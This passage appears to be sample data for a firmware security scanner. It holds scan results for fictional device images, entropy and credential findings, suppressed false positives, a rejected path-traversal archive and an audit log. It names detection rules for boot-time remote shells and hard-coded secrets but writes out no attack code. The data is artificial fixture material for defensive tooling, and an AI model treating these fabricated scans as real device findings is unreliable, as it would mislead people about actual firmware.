      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [
     {
      "rule_id": "ENT-001",
      "rule_name": "Packed-looking binary",
      "category": "entropy",
      "severity": "medium",
      "confidence": "medium",
      "path": "lib/modules/blob.bin",
      "line": null,
      "evidence": "entropy 7.98 bits/byte over 12000 bytes",
      "reason": "Entropy 7.98 is at or above the threshold 7.20 and the file is not a known compressed format.",
      "recommendation": "Identify the packer or encryption before trusting the file.",
      "id": "F001"
     },
     {
      "rule_id": "ENT-001",
      "rule_name": "Packed-looking binary",
      "category": "entropy",
      "severity": "medium",
      "confidence": "medium",
      "path": "usr/bin/sensord",
      "line": null,
      "evidence": "entropy 7.99 bits/byte over 16400 bytes",
      "reason": "Entropy 7.99 is at or above the threshold 7.20 and the file is not a known compressed format.",
      "recommendation": "Identify the packer or encryption before trusting the file.",
      "id": "F002"
     }
    ],
    "suppressed": [],
    "score": {
     "value": 20,
     "raw_points": 20,
     "level": "medium",
     "breakdown": [
      {
       "rule_id": "ENT-001",
       "rule_name": "Packed-looking binary",
       "severity": "medium",
       "hits": 2,
       "counted": 2,
       "points": 20
      }
     ],
     "recommended_action": "Review the listed findings before the image is approved.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 5.1
   }
  },
  {
   "id": "0a5d8bcc49c89b9d638b3dd0e026fdaf",
   "label": "HomeRouter R1 v1.2.0",
   "filename": "false_positives.zip",
   "sha256": "21343559e65954c3e8c094c884a72a6db735b50e7cc73c9fb2d786f39f5faef8",
   "size_bytes": 33988,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:31:02Z",
   "status": "completed",
   "score": 0,
   "level": "low",
   "finding_count": 0,
   "config_version": 1,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 1.0,
      "detail": "13 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 1.4,
      "detail": "13 files hashed, 5 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.4,
      "detail": "0 indicators, 6 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.4,
      "detail": "0 findings, 6 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 of 100, low"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": {
     "declared": true,
     "name": "HomeRouter R1",
     "vendor": "Example Networks",
     "version": "1.2.0",
     "declared_files": 12,
     "file_count": 13,
     "total_bytes": 32624,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/app.conf",
      "size": 169,
      "sha256": "377d4d6296e647406ab6e6e8961589e431df45ca24075bf4f25877255829850d",
      "type": "text",
      "category": "config",
      "entropy": 5.183
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/init.d/rcS",
      "size": 86,
      "sha256": "fc794131c6f200eb04dfd0633cb1b53ff47a4572e1baf10a1f9929382165e469",
      "type": "script",
      "category": "startup",
      "entropy": 4.413
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 127,
      "sha256": "ffc25c008df99aa698bf491e516ff511287952b197c2c5c9e0ea48e18049987b",
      "type": "text",
      "category": "config",
      "entropy": 5.385
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 70,
      "sha256": "7a9a76453b6490eb1126476abdef16574d4b126748ba2b611800bdab964af29c",
      "type": "text",
      "category": "config",
      "entropy": 4.252
     },
     {
      "path": "manifest.json",
      "size": 1632,
      "sha256": "a894fd8a239c56b199d6dd284a20ce13d908aa72241710a65f3b97d2f310fb52",
      "type": "text",
      "category": "manifest",
      "entropy": 4.752
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "usr/share/README",
      "size": 97,
      "sha256": "e070144564825c878718cbb68920c630bb6a0f131bc248c87ef691d0d5a8d641",
      "type": "text",
      "category": "other",
      "entropy": 5.053
     },
     {
      "path": "usr/share/help.zip",
      "size": 13714,
      "sha256": "3bcf477059f8d47722832f38bfa6b264d722d4b6819fe19ad6ad96e85cb436fb",
      "type": "zip",
      "category": "archive",
      "entropy": 7.977
     },
     {
      "path": "usr/share/logo.png",
      "size": 6008,
      "sha256": "028b82288a526ad5cc15d8512ee6d68eed331effa7dec349c2f7b2d7a0050680",
      "type": "png",
      "category": "archive",
      "entropy": 7.969
     },
     {
      "path": "www/index.html",
      "size": 55,
      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [],
    "suppressed": [
     {
      "rule_id": "STR-001",
      "rule_name": "Hard-coded public IP address",
      "path": "etc/app.conf",
      "line": 5,
      "reason": "192.168.1.1 is a private, local or reserved address"
     },
     {
      "rule_id": "STR-001",
      "rule_name": "Hard-coded public IP address",
      "path": "etc/app.conf",
      "line": 6,
      "reason": "255.255.255.0 is a private, local or reserved address"
     },
     {
      "rule_id": "STR-001",
      "rule_name": "Hard-coded public IP address",
      "path": "etc/app.conf",
      "line": 7,
      "reason": "1.2.3.4 follows a version label"
     },
     {
      "rule_id": "STR-002",
      "rule_name": "Plain HTTP URL",
      "path": "usr/share/README",
      "line": 1,
      "reason": "www.example.com is a documentation or local address"
     },
     {
      "rule_id": "ENT-001",
      "rule_name": "Packed-looking binary",
      "path": "usr/share/help.zip",
      "line": null,
      "reason": "zip files are compressed, so high entropy is expected"
     },
     {
      "rule_id": "ENT-001",
      "rule_name": "Packed-looking binary",
      "path": "usr/share/logo.png",
      "line": null,
      "reason": "png files are compressed, so high entropy is expected"
     },
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "path": "etc/app.conf",
      "line": 1,
      "reason": "the line is a comment"
     },
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "path": "etc/app.conf",
      "line": 2,
      "reason": "'password' is set to a placeholder, not a real value"
     },
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "path": "etc/app.conf",
      "line": 3,
      "reason": "'token' is set to a placeholder, not a real value"
     },
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "path": "etc/app.conf",
      "line": 4,
      "reason": "'api_key' is set to a placeholder, not a real value"
     },
     {
      "rule_id": "START-001",
      "rule_name": "Remote shell started at boot",
      "path": "etc/init.d/rcS",
      "line": 3,
      "reason": "the line is commented out, so it does not run"
     },
     {
      "rule_id": "SEC-003",
      "rule_name": "Cloud access key",
      "path": "usr/share/README",
      "line": 2,
      "reason": "the key is a published documentation example"
     }
    ],
    "score": {
     "value": 0,
     "raw_points": 0,
     "level": "low",
     "breakdown": [],
     "recommended_action": "No blocking issues. File the report with the firmware record.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 4.2
   }
  },
  {
   "id": "a386c9fec40607079cf40c0275b26721",
   "label": "malformed_traversal",
   "filename": "malformed_traversal.zip",
   "sha256": "e0812b2caacdf7b4d5dfda1d56af3fec7d2fdb39070b24e5f11256306305f8f2",
   "size_bytes": 266,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:34:28Z",
   "status": "rejected",
   "score": null,
   "level": null,
   "finding_count": 0,
   "config_version": 1,
   "result": {
    "status": "rejected",
    "error": {
     "code": "FL-UPL-003",
     "message": "The archive was rejected because its structure is unsafe. A file path points outside the snapshot."
    },
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "failed",
      "ms": 0.1,
      "detail": "The archive was rejected because its structure is unsafe. A file path points outside the snapshot."
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "skipped",
      "ms": 0,
      "detail": ""
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "skipped",
      "ms": 0,
      "detail": ""
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "skipped",
      "ms": 0,
      "detail": ""
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "skipped",
      "ms": 0,
      "detail": ""
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "skipped",
      "ms": 0,
      "detail": ""
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": null,
    "inventory": [],
    "findings": [],
    "suppressed": [],
    "score": null,
    "timing_ms": 0.3
   }
  },
  {
   "id": "bc560a5eacc6a061a51a2d00a6b55dd0",
   "label": "TempSensor S1 v3.1.0 (threshold 8.0)",
   "filename": "packed_sensor.zip",
   "sha256": "176dbd0721998b007fc96acfa260a7ddad418643383beae1dc1a08b906a1a927",
   "size_bytes": 41886,
   "uploaded_by": "analyst",
   "created_at": "2026-11-25T14:03:36Z",
   "status": "completed",
   "score": 0,
   "level": "low",
   "finding_count": 0,
   "config_version": 2,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 0.9,
      "detail": "11 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 1.5,
      "detail": "11 files hashed, 4 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.7,
      "detail": "0 indicators, 0 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.7,
      "detail": "0 findings, 0 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 of 100, low"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 8.0,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 2,
    "manifest": {
     "declared": true,
     "name": "TempSensor S1",
     "vendor": "Example Sensing",
     "version": "3.1.0",
     "declared_files": 10,
     "file_count": 11,
     "total_bytes": 40732,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/init.d/rcS",
      "size": 40,
      "sha256": "9798d1d3b14ed6ef140a5951deb71bcc3fb342b7ff661df4d4d2e4219f7838ac",
      "type": "script",
      "category": "startup",
      "entropy": 4.215
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 127,
      "sha256": "ffc25c008df99aa698bf491e516ff511287952b197c2c5c9e0ea48e18049987b",
      "type": "text",
      "category": "config",
      "entropy": 5.385
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 70,
      "sha256": "7a9a76453b6490eb1126476abdef16574d4b126748ba2b611800bdab964af29c",
      "type": "text",
      "category": "config",
      "entropy": 4.252
     },
     {
      "path": "lib/modules/blob.bin",
      "size": 12000,
      "sha256": "1b584c3adbc9e598d197d3ea9c3c011cca9431cd03e72431fcf631e9c2b86dca",
      "type": "binary",
      "category": "data",
      "entropy": 7.984
     },
     {
      "path": "manifest.json",
      "size": 1374,
      "sha256": "c7f6e41c0ba44fd66f773dd97bd28f63a86f1ee34eae61879c6099a4a1ab2520",
      "type": "text",
      "category": "manifest",
      "entropy": 4.729
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "usr/bin/sensord",
      "size": 16400,
      "sha256": "b30d4ef453e174ef46e8ebd7f08ea48deb8b46db1ab97ba30c182d26c5de20ef",
      "type": "elf",
      "category": "executable",
      "entropy": 7.989
     },
     {
      "path": "www/index.html",
      "size": 55,
      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [],
    "suppressed": [],
    "score": {
     "value": 0,
     "raw_points": 0,
     "level": "low",
     "breakdown": [],
     "recommended_action": "No blocking issues. File the report with the firmware record.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 4.8
   }
  }
 ],
 "audit": [
  {
   "id": 1,
   "ts": "2026-11-24T09:10:12Z",
   "actor": "analyst",
   "role": "-",
   "event": "login.failed",
   "outcome": "denied",
   "target": "",
   "detail": "",
   "ip": "127.0.0.1"
  },
  {
   "id": 2,
   "ts": "2026-11-24T09:10:31Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "login.ok",
   "outcome": "ok",
   "target": "",
   "detail": "",
   "ip": "127.0.0.1"
  },
  {
   "id": 3,
   "ts": "2026-11-24T09:12:05Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "clean_router.zip",
   "detail": "13002 bytes, sha256 c9227a12d313987d647ef296d86838baa3308fbbe8e4b5418ff71411e4fcbe73",
   "ip": "127.0.0.1"
  },
  {
   "id": 4,
   "ts": "2026-11-24T09:12:05Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "6b01c344dbe5827bec3e711f9debb1e0",
   "detail": "score 0 low, 0 findings, engine 0.1.0-standin, config v1",
   "ip": "127.0.0.1"
  },
  {
   "id": 5,
   "ts": "2026-11-24T09:15:41Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "secrets_camera.zip",
   "detail": "19142 bytes, sha256 4c0ef2a4b3865395c16f50f14c9377e16a3aca9084d98203fc2815dbbcb906e7",
   "ip": "127.0.0.1"
  },
  {
   "id": 6,
   "ts": "2026-11-24T09:15:41Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "c4b887415867511379218b2aeb2e7daf",
   "detail": "score 100 critical, 8 findings, engine 0.1.0-standin, config v1",
   "ip": "127.0.0.1"
  },
  {
   "id": 7,
   "ts": "2026-11-24T09:17:03Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "report.exported",
   "outcome": "ok",
   "target": "c4b887415867511379218b2aeb2e7daf",
   "detail": "pdf",
   "ip": "127.0.0.1"
  },
  {
   "id": 8,
   "ts": "2026-11-24T09:21:17Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "startup_gateway.zip",
   "detail": "13697 bytes, sha256 6daa4ed985d70bcf50dbdcf90c9437ff262844a0b472210ffa4dbeca12729444",
   "ip": "127.0.0.1"
  },
  {
   "id": 9,
   "ts": "2026-11-24T09:21:17Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "85961c6be2cfc730781518508f58b9cd",
   "detail": "score 100 critical, 7 findings, engine 0.1.0-standin, config v1",
   "ip": "127.0.0.1"
  },
  {
   "id": 10,
   "ts": "2026-11-24T09:26:50Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "packed_sensor.zip",
   "detail": "41886 bytes, sha256 176dbd0721998b007fc96acfa260a7ddad418643383beae1dc1a08b906a1a927",
   "ip": "127.0.0.1"
  },
  {
   "id": 11,
   "ts": "2026-11-24T09:26:50Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "9c10e84ca14bf15c2d6765040f20719d",
   "detail": "score 20 medium, 2 findings, engine 0.1.0-standin, config v1",
   "ip": "127.0.0.1"
  },
  {
   "id": 12,
   "ts": "2026-11-24T09:31:02Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "false_positives.zip",
   "detail": "33988 bytes, sha256 21343559e65954c3e8c094c884a72a6db735b50e7cc73c9fb2d786f39f5faef8",
   "ip": "127.0.0.1"
  },
  {
   "id": 13,
   "ts": "2026-11-24T09:31:02Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "0a5d8bcc49c89b9d638b3dd0e026fdaf",
   "detail": "score 0 low, 0 findings, engine 0.1.0-standin, config v1",
   "ip": "127.0.0.1"
  },
  {
   "id": 14,
   "ts": "2026-11-24T09:34:28Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "malformed_traversal.zip",
   "detail": "266 bytes, sha256 e0812b2caacdf7b4d5dfda1d56af3fec7d2fdb39070b24e5f11256306305f8f2",
   "ip": "127.0.0.1"
  },
  {
   "id": 15,
   "ts": "2026-11-24T09:34:28Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "rejected",
   "target": "a386c9fec40607079cf40c0275b26721",
   "detail": "FL-UPL-003 The archive was rejected because its structure is unsafe. A file path points outside the snapshot.",
   "ip": "127.0.0.1"
  },
  {
   "id": 16,
   "ts": "2026-11-25T13:58:02Z",
   "actor": "viewer",
   "role": "viewer",
   "event": "login.ok",
   "outcome": "ok",
   "target": "",
   "detail": "",
   "ip": "127.0.0.1"
  },
  {
   "id": 17,
   "ts": "2026-11-25T13:58:40Z",
   "actor": "viewer",
   "role": "viewer",
   "event": "authz.denied",
   "outcome": "denied",
   "target": "GET /api/admin/audit",
   "detail": "",
   "ip": "127.0.0.1"
  },
  {
   "id": 18,
   "ts": "2026-11-25T14:01:09Z",
   "actor": "admin",
   "role": "admin",
   "event": "login.ok",
   "outcome": "ok",
   "target": "",
   "detail": "",
   "ip": "127.0.0.1"
  },
  {
   "id": 19,
   "ts": "2026-11-25T14:02:20Z",
   "actor": "admin",
   "role": "admin",
   "event": "config.changed",
   "outcome": "ok",
   "target": "v1 -> v2",
   "detail": "entropy_threshold: 7.2 -> 8.0",
   "ip": "127.0.0.1"
  },
  {
   "id": 20,
   "ts": "2026-11-25T14:03:36Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.submitted",
   "outcome": "ok",
   "target": "packed_sensor.zip",
   "detail": "41886 bytes, sha256 176dbd0721998b007fc96acfa260a7ddad418643383beae1dc1a08b906a1a927",
   "ip": "127.0.0.1"
  },
  {
   "id": 21,
   "ts": "2026-11-25T14:03:36Z",
   "actor": "analyst",
   "role": "analyst",
   "event": "scan.decision",
   "outcome": "ok",
   "target": "bc560a5eacc6a061a51a2d00a6b55dd0",
   "detail": "score 0 low, 0 findings, engine 0.1.0-standin, config v2",
   "ip": "127.0.0.1"
  }
 ]
};
